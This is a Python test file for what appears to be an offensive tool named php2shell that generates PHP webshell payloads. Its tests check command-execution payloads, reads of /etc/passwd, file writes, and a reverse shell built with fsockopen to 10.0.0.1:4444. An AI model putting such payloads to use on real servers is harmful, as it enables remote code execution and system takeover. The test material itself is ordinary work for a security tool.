import hashlib

from php2shell.core.payloads import PayloadFactory, PayloadType


class TestPayloadFactory:
    def test_system_payload(self):
        result = PayloadFactory.command("whoami", PayloadType.SYSTEM)
        assert "<?php" in result
        assert "system(" in result
        assert "whoami" in result

    def test_passthru_payload(self):
        result = PayloadFactory.command("id", PayloadType.PASSTHRU)
        assert "passthru(" in result

    def test_shell_exec_payload(self):
        result = PayloadFactory.command("ls", PayloadType.SHELL_EXEC)
        assert "shell_exec(" in result

    def test_exec_payload(self):
        result = PayloadFactory.command("uname", PayloadType.EXEC)
        assert "exec(" in result

    def test_popen_payload(self):
        result = PayloadFactory.command("cat /etc/passwd", PayloadType.POPEN)
        assert "popen(" in result

    def test_proc_open_payload(self):
        result = PayloadFactory.command("whoami", PayloadType.PROC_OPEN)
        assert "proc_open(" in result

    def test_command_escaping(self):
        result = PayloadFactory.command("echo 'hello'", PayloadType.SYSTEM)
        assert "\\'" in result

    def test_phpinfo(self):
        result = PayloadFactory.phpinfo()
        assert "phpinfo()" in result

    def test_sysinfo(self):
        result = PayloadFactory.sysinfo()
        assert "php_uname()" in result
        assert "phpversion()" in result

    def test_file_read(self):
        result = PayloadFactory.file_read("/etc/passwd")
        assert "file_get_contents(" in result
        assert "/etc/passwd" in result

    def test_file_write(self):
        result = PayloadFactory.file_write("/tmp/test.txt", "hello")
        assert "file_put_contents(" in result

    def test_reverse_shell(self):
        result = PayloadFactory.reverse_shell("10.0.0.1", 4444)
        assert "fsockopen(" in result
        assert "10.0.0.1" in result
        assert "4444" in result

    def test_check_probe_and_marker(self):
        probe = PayloadFactory.check_probe()
        marker = PayloadFactory.check_marker()
        expected_md5 = hashlib.md5(b"php2shell").hexdigest()
        assert "php2shell" in probe
        assert "P2S_" in probe
        assert marker == f"P2S_{expected_md5}_S2P"

    def test_all_payload_types_produce_valid_php(self):
        for pt in PayloadType:
            result = PayloadFactory.command("test", pt)
            assert result.startswith("<?php")
            assert "?>" in result
